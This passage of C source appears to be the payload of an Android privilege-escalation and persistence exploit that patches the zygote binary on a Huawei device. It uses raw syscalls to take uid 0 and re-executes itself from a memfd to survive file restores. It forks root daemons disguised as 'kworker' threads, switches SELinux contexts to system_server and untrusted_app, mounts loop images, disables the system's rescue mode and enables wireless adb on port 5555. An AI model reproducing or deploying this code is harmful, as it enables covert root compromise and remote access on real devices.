 * readable from every domain: the escape child's stage reporter. */
static void setcomm(const char *s)
{
	(void)sc(167, 15, (ul)s, 0, 0, 0, 0);
}

/* ---- v3.25 Phase0 domain-power probe ---- */
static int pbits, tb_;		/* fresh copy in each forked probe child */

static int hfmt(char *b, long v)	/* lowercase hex, returns length */
{
	char t[8];
	int k = 0, n = 0;
	unsigned long u = (unsigned long)v;

	if (u == 0)
		t[k++] = '0';
	while (u && k < 7) {
		int d = (int)(u & 15);

		t[k++] = (char)(d < 10 ? '0' + d : 'a' + (d - 10));
		u >>= 4;
	}
	while (k)
		b[n++] = t[--k];
	return n;
}

/* record one probe result: r must be0 (works) or -errno */
static void pt(const char *label, long r)
{
	vapp(label);
	vapp("=");
	vnum(r);
	vapp(" ");
	if (r == 0)
		pbits |= (1 << tb_);
	tb_++;
}

/*
 * The battery, run in the CURRENT domain. Mounts only after a
 * successful unshare (never touch init's namespace), all of them
 * die with this process's private namespace. Every test appends
 * "<label>=<0|-errno> " to vlog; pbits gets one bit per test.
 */
static void probe_battery(void)
{
	long uns, r, fd, rr;
	char lb[80], mb[20];

	/* regression */
	uns = sc(97, 0x20000, 0, 0, 0, 0, 0);
	pt("T1", uns);

	/* T20: zygote READ an existing system_data_file (backup path:
	 * guest content in /data/system would need this) */
	fd = sc(56, AT_FDCWD, (ul)"/data/system/packages.list", 0, 0, 0, 0);
	rr = fd;
	if (fd >= 0) {
		rr = sc(63, fd, (ul)lb, 1, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
		if (rr >= 0)
			rr = 0;
	}
	pt("T20", rr);

	/* T21: zygote open loop0 O_RDONLY (the mode mount() needs —
	 * yesterday's O_RDWR test may have failed on write alone) */
	fd = sc(56, AT_FDCWD, (ul)"/dev/block/loop0", 0, 0, 0, 0);
	pt("T21", fd >= 0 ? 0 : fd);
	if (fd >= 0)
		(void)sc(57, fd, 0, 0, 0, 0, 0);

	if (uns == 0) {
		/* R3e': mount the PRE-ATTACHED loop0 (leg B attaches it)
		 * onto /data/system/.guest, retrying until attached */
		r = sc(34, AT_FDCWD, (ul)"/data/system/.guest", 0755, 0, 0, 0);
		pt("R3d", r);
		if (r == 0) {
			long mnt = -6;
			int tries;

			for (tries = 0; tries < 16 && mnt != 0; tries++) {
				mnt = sc(40, (ul)"/dev/block/loop0",
					 (ul)"/data/system/.guest",
					 (ul)"ext4", 1, 0, 0);
				if (mnt != 0) {
					long ts[2];

					ts[0] = 0;
					ts[1] = 500000000;
					(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
				}
			}
			pt("R3e", mnt);
			if (mnt == 0) {
				fd = sc(56, AT_FDCWD,
					(ul)"/data/system/.guest/marker.txt",
					0, 0, 0, 0);
				pt("R3f", fd >= 0 ? 0 : fd);
				if (fd >= 0) {
					rr = sc(63, fd, (ul)mb, 15, 0, 0, 0);
					(void)sc(57, fd, 0, 0, 0, 0, 0);
					if (rr > 0) {
						mb[rr] = 0;
						vapp("R3fcontent=");
						vapp(mb);
						vapp(" ");
					}
					rr = sc(8, (ul)"/data/system/.guest/marker.txt",
						(ul)"security.selinux", (ul)lb, 63, 0, 0);
					if (rr > 0) {
						lb[rr] = 0;
						vapp("R3flabel=");
						vapp(lb);
						vapp(" ");
					} else {
						vapp("R3flabel=none ");
					}
				}
				(void)sc(39, (ul)"/data/system/.guest", 0, 0, 0, 0, 0);
			}
			(void)sc(35, AT_FDCWD, (ul)"/data/system/.guest", 0x200, 0, 0, 0);
		}
	}
}

/* leg B: system_server domain — the loop ATTACH candidate (block_device
 * access unknown for every domain we can reach; shell and zygote are
 * both proven denied). Also implicitly tests system_server's read of
 * shell_data (the image file). Report via /data/system/.pbs (own class)
 * with comm "b<hex>" as the guaranteed fallback. */
static void probe_b2(void)
{
	long lp, img, r;

	lp = sc(56, AT_FDCWD, (ul)"/dev/block/loop0", 2, 0, 0, 0);
	pt("B1", lp >= 0 ? 0 : lp);
	img = sc(56, AT_FDCWD, (ul)"/data/local/tmp/t.img", 0, 0, 0, 0);
	pt("B2", img >= 0 ? 0 : img);
	if (lp >= 0 && img >= 0) {
		r = sc(29, lp, 0x4C00, img, 0, 0, 0);	/* LOOP_SET_FD */
		pt("B3", r);
		/* on success LEAVE IT ATTACHED (leg A mounts it; closing
		 * the fds does not detach) */
	}
	if (img >= 0)
		(void)sc(57, img, 0, 0, 0, 0, 0);
	if (lp >= 0)
		(void)sc(57, lp, 0, 0, 0, 0, 0);
}

/* write the vlog report; on write failure keep the result reachable
 * through comm (works in every domain) and sleep forever */
static void probe_report(const char *path, char pfx)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)path, O_WRT, 0644, 0, 0);

	if (fd >= 0) {
		(void)sc(52, fd, 0644, 0, 0, 0, 0);	/* umask would give0600 */
		(void)sc(64, fd, (ul)vlog, (ul)vln, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
		sc(93, 0, 0, 0, 0, 0, 0);	/* report on disk: done */
	}
	{
		char c[8];
		int n = 0;

		c[n++] = pfx;
		n += hfmt(c + n, pbits);
		c[n] = 0;
		setcomm(c);
	}
	for (;;) {
		long ts[2];

		ts[0] = 1;
		ts[1] = 0;
		(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
	}
}

/*
 * v3.20 LOOPS ENTRY: forks the three renamed root loops, then exits.
 * Reached from the -DLOOPS_ONLY build (staged at
 * /data/local/tmp/stage/pL, exec'd by the escape child) OR in-image
 * from the escape child after PR_SET_MM_EXE_FILE. One set per boot
 * (.l32 O_EXCL lock — the escape child unlinks stale state first; a
 * lock loser hangs so init never sees a service exit loop).
 */
static void __attribute__((noreturn)) loops_entry(void)
{
	long c;
	int lk;

	if (sc(174, 0, 0, 0, 0, 0, 0) != 0)
		sc(93, 0, 0, 0, 0, 0, 0);	/* not uid0: nothing to do */
	setcomm("kloop");	/* uniform host-side detection */

	lk = (int)sc(56, AT_FDCWD, (ul)"/data/dalvik-cache/.l32",
		     1 | 64 | 128, 0644, 0, 0);	/* O_WRONLY|O_CREAT|O_EXCL */
	if (lk == -17)
		hang();				/* EEXIST: set already running */
	/* EACCES (dalvik-cache unwritable from untrusted fallback): run
	 * unlocked — the host verifies via TCP ports + ps, not markers. */
	if (lk >= 0)
		(void)sc(57, (ul)lk, 0, 0, 0, 0, 0);
	kline("loops: escape running\n");

	c = sc(220, 17, 0, 0, 0, 0, 0);
	if (c == 0) {
		(void)sc(157, 0, 0, 0, 0, 0, 0);	/* setsid */
		(void)sc(167, 15, (ul)"kworker01", 0, 0, 0, 0);
		mk("/data/dalvik-cache/.L1", "1");
		server_loop();			/* never returns */
	}
	c = sc(220, 17, 0, 0, 0, 0, 0);
	if (c == 0) {
		(void)sc(167, 15, (ul)"kworker02", 0, 0, 0, 0);
		mk("/data/dalvik-cache/.L2", "1");
		v2_helper();			/* never returns */
	}
	c = sc(220, 17, 0, 0, 0, 0, 0);
	if (c == 0) {
		(void)sc(167, 15, (ul)"kworker03", 0, 0, 0, 0);
		mk("/data/dalvik-cache/.L3", "1");
		v2_container();			/* never returns */
	}
	sc(93, 0, 0, 0, 0, 0, 0);	/* loops forked: exit (init restarts
					 * the service; lock loser hangs) */
}

void pw_main(unsigned long entry_sp)
{
	ul argv_ul, envp_ul;
	long argc, uid;
	char **argv, **envp;

	argc = *(long *)entry_sp;
	argv = (char **)(entry_sp + 8);
	envp = argv + argc + 1;
	argv_ul = (ul)argv;
	envp_ul = (ul)envp;
	g_envp = envp;

	(void)sc(146, 0, 0, 0, 0, 0, 0);	/* setuid(0) */
	(void)sc(144, 0, 0, 0, 0, 0, 0);	/* setgid(0) */

#ifdef LOOPS_ONLY
	loops_entry();	/* v3.20: never returns */
#endif

	uid = sc(174, 0, 0, 0, 0, 0, 0);
	if (uid == 0) {
		/* v11: zygote-restart path. Fork the independent root
		 * server (setsid -> survives us), then poll for the
		 * shell-created exit file. go.sh restores app_process64
		 * BEFORE creating it, so our exit makes init restart the
		 * REAL zygote => homescreen; the server child keeps
		 * serving => persistent root on a working phone. */
		if (!in_zygote())
			sc(93, 0, 0, 0, 0, 0, 0);	/* not zygote: done */

		/* v3.0 SELF-PLANT: copy our own image (/proc/self/exe = the
		 * patched app_process64 page-cache view) into
		 * /data/dalvik-cache/.zy — zygote holds ALL perms on
		 * dalvikcache_data_file incl. execute, creates there
		 * inherit that type (no exec transition -> stays zygote),
		 * and uid0+dac_override clears DAC. Then execve it:
		 * from THAT moment our text lives in dalvik-cache pages,
		 * which the dwrap restore of app_process64 can never touch
		 * — killing the long-standing "restore rewrites our live
		 * instruction pages" problem (children included: they fork
		 * from this image). Guard: if our exe path already IS the
		 * planted file (readlink), skip to avoid an exec loop. */
		{
			/* v3.8 MEMFD PLANT: execve-from-dalvik-cache = EACCES(13) with
			 * every visible rule granted; private-tmpfs create also failed
			 * (stage4: label-default). memfd sidesteps BOTH: memfd has no
			 * path/dir (no avc dir/file-create games), zygote creates
			 * memfds all the time (type zygote_tmpfs = ALL perms incl
			 * execute), and the restore can never touch anonymous memfd
			 * pages — payload + future children become restore-proof. */
			char ex[128];
			long n = sc(78, AT_FDCWD, (ul)"/proc/self/exe", (ul)ex, 127, 0, 0);
			int already = 0;
			if (n > 0) {
				long i2;
				ex[n < 127 ? n : 127] = 0;
				for (i2 = 0; i2 + 5 < n; i2++)
					if (ex[i2]=='m' && ex[i2+1]=='e' && ex[i2+2]=='m' &&
					    ex[i2+3]=='f' && ex[i2+4]=='d')
						already = 1;	/* already running FROM a memfd */
			}
			if (!already) {
				/* clean stale markers */
				(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.m_ok", 0, 0, 0, 0);
				(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.m_fail", 0, 0, 0, 0);
				{
					long fd = sc(279, (ul)"zy", 0, 0, 0, 0, 0);	/* memfd_create */
					if (fd >= 0) {
						int s2 = (int)sc(56, AT_FDCWD, (ul)"/proc/self/exe", 0, 0, 0, 0);
						long w2 = -1;
						if (s2 >= 0) {
							char b2[4096];
							long r2;
							w2 = 0;
							for (;;) {
								r2 = sc(63, (ul)s2, (ul)b2, 4096, 0, 0, 0);
								if (r2 <= 0)
									break;
								if (sc(64, (ul)fd, (ul)b2, (ul)r2, 0, 0, 0) != r2)
									break;
								w2 += r2;
							}
							(void)sc(57, (ul)s2, 0, 0, 0, 0, 0);
						}
						(void)sc(52, (ul)fd, 0700, 0, 0, 0, 0);	/* fchmod */
						if (w2 > 0) {
							int okf = (int)sc(56, AT_FDCWD, (ul)"/data/dalvik-cache/.m_ok", O_WRT, 0644, 0, 0);
							if (okf >= 0) {
								(void)sc(52, (ul)okf, 0644, 0, 0, 0, 0);
								(void)sc(57, (ul)okf, 0, 0, 0, 0, 0);
							}
							/* execveat(fd, "", AT_EMPTY_PATH) = fexecve */
							sc(281, (ul)fd, (ul)"", (ul)argv_ul, (ul)envp_ul, 0x1000, 0);
							/* failed: record errno */
							{
								int mf = (int)sc(56, AT_FDCWD, (ul)"/data/dalvik-cache/.m_fail", O_WRCREATE2, 0644, 0, 0);
								if (mf >= 0) {
									(void)sc(52, (ul)mf, 0644, 0, 0, 0, 0);
									(void)sc(57, (ul)mf, 0, 0, 0, 0, 0);
								}
							}
						}
					(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
					}
				}
			}
		}
		vpath = "/sdcard/v2p.log";
		kline("v2: parent in zygote\n");
		vfile(vpath);
		/* v3.12: who spawned us? PPID=1 -> init's zygote service */
		{
			char pp[48];
			int pi = 0;
			long ids[2];
			int q;

			ids[0] = sc(172, 0, 0, 0, 0, 0, 0);	/* getpid */
			ids[1] = sc(173, 0, 0, 0, 0, 0, 0);	/* getppid */
			pp[pi++] = 'p';
			for (q = 0; q < 2; q++) {
				char tb[24];
				int k = 0, j;
				long v = ids[q];

				if (v == 0)
					tb[k++] = '0';
				while (v) {
					tb[k++] = (char)('0' + (v % 10));
					v /= 10;
				}
				if (q == 0)
					pp[pi++] = ' ';
				pp[pi++] = 'p';
				while (k)
					pp[pi++] = tb[--k];
				(void)j;
			}
			pp[pi++] = '\n';
			pp[pi] = 0;
			mk("/data/dalvik-cache/.pp", pp);
		}
		cow_own_pages();	/* v3.9: privatize text (RWX-window fix)
					 * so the restore can never rewrite our
					 * live instructions -> parent survives,
					 * children fork from private text */

		install_handlers();	/* v3.12: record any signal we
					 * receive into .sig (SIGKILL is
					 * uncatchable -> absent .sig = SIGKILL) */

		/* v3.11: guard child rides out the restore (forked AFTER
		 * cow -> it has private text too) and reports the parent's
		 * fate + the file state every 500ms into .hb. */
		{
			long g = sc(220, 17, 0, 0, 0, 0, 0);

			if (g == 0)
				guard_loop();	/* never returns */
		}

		/* v3.28 MAKE-OR-BREAK PROBE:
		 *  leg A (zygote): T20 read system_data, T21 open loop0
		 *     O_RDONLY, R3e' mount the pre-attached loop -> guest tree
		 *  leg B (system_server): B1 open loop0, B2 read image
		 *     (shell_data!), B3 LOOP_SET_FD = THE attach
		 * Reports: .probe_z (adb-readable), .pbs + comm "b<hex>". */
		{
			long c;

			(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.probe_z", 0, 0, 0, 0);
			c = sc(220, 17, 0, 0, 0, 0, 0);
			if (c == 0) {
				(void)sc(157, 0, 0, 0, 0, 0, 0);
				probe_battery();
				probe_report("/data/dalvik-cache/.probe_z", 'z');
			}
			c = sc(220, 17, 0, 0, 0, 0, 0);
			if (c == 0) {
				long r1;

				(void)sc(157, 0, 0, 0, 0, 0, 0);
				r1 = setcon_ctx("u:r:system_server_startup:s0");
				pt("SC1", r1 >= 0 ? 0 : r1);
				r1 = setcon_ctx("u:r:system_server:s0");
				pt("SC2", r1 >= 0 ? 0 : r1);
				probe_b2();
				probe_report("/data/system/.pbs", 'b');
			}
		}
		/* v3.29 SURVIVAL PROBES: we run as zygote/uid0 — the only
		 * domain that might get `set` on these. disarm Huawei/AOSP
		 * rescue (kills the ~13.5min stall budget) and arm wireless
		 * adb for every future boot (kills the USB/PIN dance).
		 * Host verifies with getprop during the stall; rc lives in
		 * the property_service answer, not here. */
		{
			const char *props[2][3];

			props[0][0] = "persist.sys.disable_rescue";
			props[0][1] = "1";
			props[0][2] = 0;
			props[1][0] = "persist.adb.tcp.port";
			props[1][1] = "5555";
			props[1][2] = 0;
			{
				int pi;

				for (pi = 0; pi < 2; pi++) {
					long c = sc(220, 17, 0, 0, 0, 0, 0);

					if (c == 0) {
						char *a[4];

						(void)sc(157, 0, 0, 0, 0, 0, 0);
						a[0] = (char *)"setprop";
						a[1] = (char *)props[pi][0];
						a[2] = (char *)props[pi][1];
						a[3] = 0;
						sc(221, (ul)"/system/bin/setprop",
						   (ul)a, envp_ul, 0, 0, 0);
						sc(93, 127, 0, 0, 0, 0, 0);
					}
				}
			}
		}
		/* v2.7 TWO-STAGE: poll until go.sh has RESTORED the file
		 * (e_type 03). We deliberately fork NOTHING while patched:
		 * the restore's kTLS write poisons live instruction pages
		 * (skip-restore experiment) — so the payload itself must be
		 * the only process riding out the restore, exactly like v11.
		 * Once stock: fork the three children (they are born AFTER
		 * the restore, so they can never be killed by it), then
		 * execve the real zygote from /system/bin — stock file =
		 * zygote_exec type = avc-clean, the v11-proven handoff. */
		{
			int polls = 0;
			int rescued = 0;

			for (;;) {
				/* v3.15 SIDE-CHANNEL: the killer kills processes
				 * that OPEN app_process64 after a write event
				 * (proven: parent died at its first post-write
				 * re-open while init's exec survived). So we
				 * NEVER open the watched file here: the host
				 * dwrap-writes "GO" into our own .pp marker
				 * right after the .z1 write — reading .pp is
				 * never kill-targeted. */
				{
					unsigned char g[2];
					int gfd = (int)sc(56, AT_FDCWD,
						(ul)"/data/dalvik-cache/.pp",
						0, 0, 0, 0);

					if (gfd >= 0) {
						if (sc(67, (ul)gfd, (ul)g, 2, 0,
						      0, 0) == 2 &&
						    g[0] == 'G' && g[1] == 'O') {
							(void)sc(57, (ul)gfd, 0, 0,
								0, 0, 0);
							break;	/* GO: .z1 landed */
						}
						(void)sc(57, (ul)gfd, 0, 0, 0, 0,
							 0);
					}
				}
				(void)sc(39, (ul)"/data/system", 9, 0, 0, 0, 0);
				polls++;
				/* v2.10 SELF-RESCUE at 15s: manual crasher clicks have no gosh;
				 * hasn't come after 60s, do it OURSELVES: fork a
				 * child, dyntransition to untrusted_app (proven
				 * link; appdomain holds ALL perms on
				 * shell_data_file incl execute, uid0 clears DAC
				 * traverse) and exec u466 dwrap .orig. Without
				 * this, a dead gosh leaves the phone with NO
				 * zygote and NO system_server for minutes —
				 * repeated occurrences trip Huawei's rescue
				 * (eRecovery). The framework must never depend
				 * on the launcher script being alive. */
				if (polls == 2 && !rescued) {
					long c = sc(220, 17, 0, 0, 0, 0, 0);

					rescued = 1;
					if (c == 0) {
						char *a[6];

						(void)sc(157, 0, 0, 0, 0, 0, 0);
						setcon_untrusted();
						a[0] = (char *)"u466";
						a[1] = (char *)"dwrap";
						a[2] = (char *)"/system/bin/app_process64";
						a[3] = (char *)"/data/local/tmp/.orig";
						a[4] = (char *)"0";
						a[5] = 0;
						sc(221, (ul)"/data/local/tmp/u466",
						   (ul)a, envp_ul, 0, 0, 0);
						sc(93, 127, 0, 0, 0, 0, 0);
					}
				}
				/* v3.14 BEAT: parent just opened+preadd the file ->
				 * host waits ~2.2s (parent deep in sleep, last-open
				 * outside the killer's window) then does the STOCK
				 * write; parent wakes <=4s later, sees e=03, forks,
				 * execs stock -> real zygote. */
				{
					int bfd = (int)sc(56, AT_FDCWD,
						(ul)"/data/dalvik-cache/.poll",
						0x441, 0644, 0, 0);

					if (bfd >= 0) {
						(void)sc(64, (ul)bfd, (ul)".", 1,
							 0, 0, 0);
						(void)sc(57, (ul)bfd, 0, 0, 0, 0,
							 0);
					}
				}
				{
					long ts[2];

					ts[0] = 1;	/* v3.18:1s cadence — avoid being a constant .pp opener */
					ts[1] = 0;
					(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
				}
			}
		}
		mk("/data/dalvik-cache/.d1", "1");	/* GO seen */

		/* v3.21: the escape fired at stall start; GO is now a
		 * no-op. Parent stays the sacrificial zygote64 service
		 * child and waits for the .z1 kill (init then restarts
		 * the service from .z1 -> framework). */
		kline("v3.21: GO no-op, waiting for .z1\n");
		mk("/data/dalvik-cache/.d4", "1");	/* GO seen */
		/* parent waits for the .z1 kill (init recovers the
		 * framework); never exec, never exit while the file is
		 * still our payload. */
		for (;;) {
			long ts[2];

			ts[0] = 1;
			ts[1] = 0;
			(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
		}
	}

	/*
	 * Passthrough (uid2000 execs of the patched app_process64):
	 *  - argv0 contains "app_process" -> real binary at
	 *    /data/local/tmp/.a64 via linker64
	 *  - argv0 is "sh"/".../sh" -> saved mksh (.origsh)
	 *  - anything else -> saved toybox/app64 (.orig)
	 */
	{
		char *a0 = argv[0] ? argv[0] : (char *)"";
		long l = 0, i;

		while (a0[l])
			l++;
		for (i = 0; i + 11 <= l; i++) {
			if (a0[i] == 'a' && a0[i + 1] == 'p' &&
			    a0[i + 2] == 'p' && a0[i + 3] == '_' &&
			    a0[i + 4] == 'p' && a0[i + 5] == 'r' &&
			    a0[i + 6] == 'o' && a0[i + 7] == 'c' &&
			    a0[i + 8] == 'e' && a0[i + 9] == 's' &&
			    a0[i + 10] == 's')
				handoff(argv, envp);	/* no return */
		}
		if (l >= 2 && a0[l - 1] == 'h' && a0[l - 2] == 's' &&
		    (l == 2 || a0[l - 3] == '/'))
			sc(221, (ul)"/data/local/tmp/.origsh", argv_ul,
			   envp_ul, 0, 0, 0);
		else
			sc(221, (ul)"/data/local/tmp/.orig", argv_ul,
			   envp_ul, 0, 0, 0);
	}

	/* only reached if the fallbacks are missing/unexecutable */
	(void)sc(56, AT_FDCWD, (ul)"/data/local/tmp/.u466_attempted",
		 O_WRCREATE2, 0666, 0, 0);
	sc(93, 127, 0, 0, 0, 0, 0);
}
